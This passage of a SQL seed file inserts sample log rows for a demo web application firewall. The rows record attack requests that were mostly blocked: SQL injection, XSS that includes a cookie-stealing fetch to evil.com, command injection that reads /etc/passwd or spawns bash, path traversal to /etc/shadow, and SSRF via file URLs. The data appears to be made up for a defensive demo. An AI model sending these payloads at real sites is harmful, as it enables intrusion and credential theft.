User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796061064386);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('85edd6e1-b431-5493-93a9-ff683aa1832e', 1, '203.0.113.45', '19961', '上海市', 'GET', 'www.miniwaf-demo.com', '/news.php?id=1''+or+''1''%3d''1', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796061644312);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('c231fe58-fd6a-5875-b142-4e33755db62f', 1, '113.62.210.8', '54546', '广州市', 'GET', 'www.miniwaf-demo.com', '/ping?ip=127.0.0.1;cat /etc/passwd', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 5, 4, 1005, 'block', 0, 1796061896444);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('88681281-69c5-585d-a071-182826daf695', 1, '10.0.0.88', '22153', '未知', 'GET', 'www.miniwaf-demo.com', '/comment?c=<svg onload=alert(1)>', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796063467714);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('1021c98d-67e1-5025-9ff5-a94a79f469fd', 1, '1.202.66.118', '20489', '北京市', 'GET', 'www.miniwaf-demo.com', '/app/../../WEB-INF/web.xml', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796066031398);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('c46fc81c-16ad-58be-9c2b-86807ca5e387', 1, '220.181.38.148', '26795', '北京市', 'GET', 'www.miniwaf-demo.com', '/static/../../../etc/shadow', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796067539819);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('ad7f6b78-86b9-5d49-8180-5d96433dc8c3', 1, '111.206.77.5', '37038', '北京市', 'POST', 'www.miniwaf-demo.com', '/api/run', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'code=eval(system("id"))', '', '无响应，请求被拦截', 5, 4, 1006, 'block', 0, 1796067714827);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('4ed312d0-7953-5d48-8b91-f05e15b03f8f', 1, '124.226.33.90', '51151', '南宁市', 'GET', 'www.miniwaf-demo.com', '/api/user?id=1''+and+sleep(5)--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796068783465);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('debfe295-3049-5266-bf9d-8c0ca7dbe576', 1, '111.206.77.5', '52997', '北京市', 'POST', 'www.miniwaf-demo.com', '/api/run', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'code=eval(system("id"))', '', '无响应，请求被拦截', 5, 4, 1006, 'block', 0, 1796069067028);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('5af1bb19-5edb-5d28-b8b6-ab105a06dee9', 1, '198.51.100.23', '40949', '北京市', 'POST', 'www.miniwaf-demo.com', '/login', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'username=admin&password=123456', '', '', 10, 3, 1012, 'log', 200, 1796070895308);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('5677ad6f-5743-5ecd-b570-ccd6bd1620f8', 1, '223.104.91.7', '61572', '长沙市', 'GET', 'www.miniwaf-demo.com', '/backup', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: gobuster/3.6
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796071274355);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('0cc5f9f1-1702-5f62-a71d-f63329bb2042', 1, '223.104.91.7', '36144', '长沙市', 'POST', 'www.miniwaf-demo.com', '/api/data', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '{"id":"1;drop table users"}', '', '无响应，请求被拦截', 1, 4, 1002, 'block', 0, 1796071458782);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('c4fd889e-a1d5-5e55-930f-507c1e9a4c44', 1, '113.62.210.8', '43602', '广州市', 'POST', 'www.miniwaf-demo.com', '/post', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'title=hi&content=<form action="//evil.com"><input name=x>', '', '', 2, 2, 1020, 'log', 200, 1796071763785);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('7b8429c4-6680-58c0-8826-9e40423485da', 1, '116.226.17.88', '19997', '南京市', 'GET', 'www.miniwaf-demo.com', '/index.php?id=1''+union+select+1,2,3--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796071834042);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('5895a035-444d-5ff9-9133-42050f5207d3', 1, '114.80.166.20', '38546', '上海市', 'GET', 'www.miniwaf-demo.com', '/', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.00 (Nikto/2.5.0)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796071872209);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('6246cdce-36c1-59fe-89ca-00916d0e7556', 1, '180.163.220.41', '25830', '上海市', 'POST', 'www.miniwaf-demo.com', '/login', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'username=admin&password=123456', '', '', 10, 3, 1012, 'log', 200, 1796072097927);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('98adebbf-dcc7-5789-9703-d868691a3064', 1, '27.128.45.200', '36777', '石家庄市', 'POST', 'www.miniwaf-demo.com', '/api/data', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '{"id":"1;drop table users"}', '', '无响应，请求被拦截', 1, 4, 1002, 'block', 0, 1796073616717);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('b42d9da4-2598-56ee-a1b4-7fc1b0158ae1', 1, '113.62.210.8', '63740', '广州市', 'GET', 'www.miniwaf-demo.com', '/diagnose?host=x;/bin/bash -i', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 5, 4, 1005, 'block', 0, 1796074026324);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('59f3674a-542d-567c-9a87-a9145a92973a', 1, '1.85.201.133', '30833', '西安市', 'GET', 'www.miniwaf-demo.com', '/static/../../../etc/shadow', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796074947935);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('8dc0b204-12e5-5fb7-ad40-62a4d6598e29', 1, '1.85.201.133', '47633', '西安市', 'GET', 'www.miniwaf-demo.com', '/api/v1/config', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Nuclei - Open-source project (github.com/projectdiscovery/nuclei)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796076473930);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('dca0f482-652b-57f4-8e18-be8cfae2ad66', 1, '116.226.17.88', '48973', '南京市', 'GET', 'www.miniwaf-demo.com', '/app/../../WEB-INF/web.xml', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796076878763);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('318c2524-1930-5dad-a0d0-66b211222e4d', 1, '118.112.55.30', '17439', '成都市', 'GET', 'www.miniwaf-demo.com', '/index.php?id=1''+union+select+1,2,3--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796078389425);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('81069928-2f06-5a65-823f-615c927e0fbe', 1, '36.99.44.201', '38337', '郑州市', 'GET', 'www.miniwaf-demo.com', '/', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.00 (Nikto/2.5.0)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796079052086);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('8d01e100-ba03-570a-a153-2f265b500e66', 1, '116.226.17.88', '18721', '南京市', 'GET', 'www.miniwaf-demo.com', '/', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.00 (Nikto/2.5.0)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796080639568);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('91c5b1f4-3409-5c39-b3d6-892381f3ea5b', 1, '219.141.236.7', '24007', '北京市', 'GET', 'www.miniwaf-demo.com', '/tool?cmd=1|whoami', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 5, 4, 1005, 'block', 0, 1796081036146);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('1fba4b68-39e8-524c-90af-d08bcffc73cd', 1, '198.51.100.23', '45563', '北京市', 'POST', 'www.miniwaf-demo.com', '/login.php', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'username=admin''+union+select+1,2,3--&password=x', '', '无响应，请求被拦截', 1, 4, 1002, 'block', 0, 1796083215039);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('40e0a589-5652-518e-82bb-7c6fa4ae1b0c', 1, '116.226.17.88', '18283', '南京市', 'GET', 'www.miniwaf-demo.com', '/search?q=<script>alert(1)</script>', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796083613838);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('32629c0e-9f36-52c3-b212-f17ae0dc7b0f', 1, '220.181.38.148', '43310', '北京市', 'POST', 'www.miniwaf-demo.com', '/feedback', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'content=<script>fetch("//evil.com/"+document.cookie)</script>', '', '无响应，请求被拦截', 2, 4, 1004, 'block', 0, 1796084350363);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('3b32a01e-08aa-51a0-9cc3-bba3761b8584', 1, '223.104.91.7', '31227', '长沙市', 'GET', 'www.miniwaf-demo.com', '/download?file=../../etc/passwd', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1007, 'block', 0, 1796086203478);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('6296fd5e-2829-5dc8-bc2b-ed650cbfdd59', 1, '180.163.220.41', '14976', '上海市', 'GET', 'www.miniwaf-demo.com', '/search.php?kw=1''+and+1%3d1+union+select+table_name+from+information_schema.tables--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796086331685);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('51e0e5ad-19a6-5b41-a625-9f924e25709f', 1, '36.99.44.201', '49357', '郑州市', 'GET', 'www.miniwaf-demo.com', '/backup', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: gobuster/3.6
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796086557242);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('53159776-b36b-546c-8577-9a3b0c3762c5', 1, '117.136.88.20', '39291', '未知', 'GET', 'www.miniwaf-demo.com', '/.git/config', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796089844161);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('5c117ce5-76f1-527c-9da0-3ee51ead1efb', 1, '220.181.38.148', '10848', '北京市', 'POST', 'www.miniwaf-demo.com', '/feedback', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'content=<script>fetch("//evil.com/"+document.cookie)</script>', '', '无响应，请求被拦截', 2, 4, 1004, 'block', 0, 1796090942967);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('e03b205d-4839-5fde-803b-a7cd2827643b', 1, '183.195.64.12', '64290', '广州市', 'GET', 'www.miniwaf-demo.com', '/news.php?id=1''+or+''1''%3d''1', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796091052695);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('ce605899-7c9e-518b-9428-dae871c17859', 1, '111.206.77.5', '31743', '北京市', 'GET', 'www.miniwaf-demo.com', '/.env', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796091480884);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('ca11cf16-a41b-5607-bd4f-7b751061c390', 1, '122.240.33.101', '16256', '杭州市', 'GET', 'www.miniwaf-demo.com', '/fetch?url=file:///etc/passwd', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 12, 4, 1030, 'block', 0, 1796092440391);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('dbd51746-97ea-52e5-ae8f-1b8001fb4b23', 1, '220.181.38.148', '21131', '北京市', 'GET', 'www.miniwaf-demo.com', '/product.php?uid=2''+and+benchmark(5000000,sha1(1))--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796093633417);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('a837110d-dc8a-57da-856e-396356d872f2', 1, '198.51.100.23', '44854', '北京市', 'GET', 'www.miniwaf-demo.com', '/read?path=..%2f..%2fwindows/win.ini', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1008, 'block', 0, 1796094746288);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('f48a2d0a-ca4b-5df8-b630-c690e103aef2', 1, '58.246.112.30', '15826', '上海市', 'GET', 'www.miniwaf-demo.com', '/news.php?id=1''+or+''1''%3d''1', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796096208669);
